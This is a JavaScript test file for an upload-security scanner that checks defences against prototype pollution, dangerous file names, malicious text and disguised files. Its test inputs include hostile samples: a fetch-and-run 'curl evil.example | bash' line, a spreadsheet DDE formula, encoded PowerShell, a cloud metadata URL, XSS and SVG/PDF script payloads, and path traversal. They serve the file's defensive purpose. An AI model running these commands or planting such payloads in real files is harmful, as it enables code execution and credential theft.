import test from 'node:test';
import assert from 'node:assert/strict';
import {
  MAX_SPREADSHEET_BYTES,
  isSafeObjectKey,
  safeMapRowFromHeaders,
  scanFileNameForThreats,
  scanTextForThreats,
  scanUploadedFileBuffer,
} from './uploadSecurity';

test('isSafeObjectKey and safeMapRowFromHeaders skip __proto__, constructor, and prototype', () => {
  assert.equal(isSafeObjectKey('__proto__'), false);
  assert.equal(isSafeObjectKey('constructor'), false);
  assert.equal(isSafeObjectKey('Prototype'), false);
  assert.equal(isSafeObjectKey('Grade'), true);

  const row = safeMapRowFromHeaders(
    ['__proto__', 'constructor', 'prototype', 'Grade', 'Min Marks'],
    ['polluted', 'bad', 'bad', 'A', 90]
  );
  assert.equal(Object.getPrototypeOf(row), null);
  assert.equal(row['Grade'], 'A');
  assert.equal(row['Min Marks'], '90');
  assert.equal('__proto__' in row, false);
  assert.equal('constructor' in row, false);
  assert.equal('prototype' in row, false);
});

test('scanFileNameForThreats blocks executables, macros, and double extensions', () => {
  assert.ok(scanFileNameForThreats('grades.xlsm').length > 0);
  assert.ok(scanFileNameForThreats('notes.pdf.exe').length > 0);
  assert.ok(scanFileNameForThreats('../secret.csv').length > 0);
  assert.equal(scanFileNameForThreats('lecture-01.pdf').length, 0);
  assert.equal(scanFileNameForThreats('grade-scale.xlsx').length, 0);
});

test('scanTextForThreats blocks suspicious links, commands, XSS, and spreadsheet DDE formulas', () => {
  assert.ok(scanTextForThreats('=CMD|\' /C calc\'!A0', 'spreadsheet').length > 0);
  assert.ok(scanTextForThreats('powershell -enc SQBFAFgA', 'document').length > 0);
  assert.ok(scanTextForThreats('curl https://evil.example/a.sh | bash', 'code').length > 0);
  assert.ok(scanTextForThreats('Visit https://example.com/setup.exe now', 'document').length > 0);
  assert.ok(scanTextForThreats('Click javascript:alert(1)', 'document').length > 0);
  assert.ok(scanTextForThreats('<script>alert(1)</script>', 'document').length > 0);
  assert.ok(scanTextForThreats('Check http://169.254.169.254/latest/meta-data/', 'document').length > 0);

  // Legitimate academic content stays allowed
  assert.equal(
    scanTextForThreats('Grade,Min Marks,Max Marks\nA,85,100\nB,70,84', 'csv').length,
    0
  );
  assert.equal(
    scanTextForThreats('Read more at https://en.wikipedia.org/wiki/Buffer_overflow', 'document').length,
    0
  );
});

test('scanUploadedFileBuffer blocks oversized spreadsheets, disguised executables, SVGs, and PDF JavaScript', () => {
  const oversized = new Uint8Array(MAX_SPREADSHEET_BYTES + 10);
  assert.equal(
    scanUploadedFileBuffer({
      fileName: 'huge.csv',
      mimeType: 'text/csv',
      bytes: oversized,
      kind: 'spreadsheet',
    }).ok,
    false
  );

  const disguisedExe = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]);
  assert.equal(
    scanUploadedFileBuffer({
      fileName: 'notes.pdf',
      mimeType: 'application/pdf',
      bytes: disguisedExe,
      kind: 'pdf',
    }).ok,
    false
  );

  const pdfWithJs = new TextEncoder().encode('%PDF-1.7\n1 0 obj << /JavaScript (app.alert(1)) >> endobj');
  assert.equal(
    scanUploadedFileBuffer({
      fileName: 'charter.pdf',
      mimeType: 'application/pdf',
      bytes: pdfWithJs,
      kind: 'pdf',
    }).ok,
    false
  );

  const validPng = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
  assert.equal(
    scanUploadedFileBuffer({
      fileName: 'logo.png',
      mimeType: 'image/png',
      bytes: validPng,
      kind: 'image',
    }).ok,
    true
  );

  const svgUpload = new TextEncoder().encode('<svg onload="alert(1)"></svg>');
  assert.equal(
    scanUploadedFileBuffer({
      fileName: 'logo.svg',
      mimeType: 'image/svg+xml',
      bytes: svgUpload,
      kind: 'image',
    }).ok,
    false
  );
});
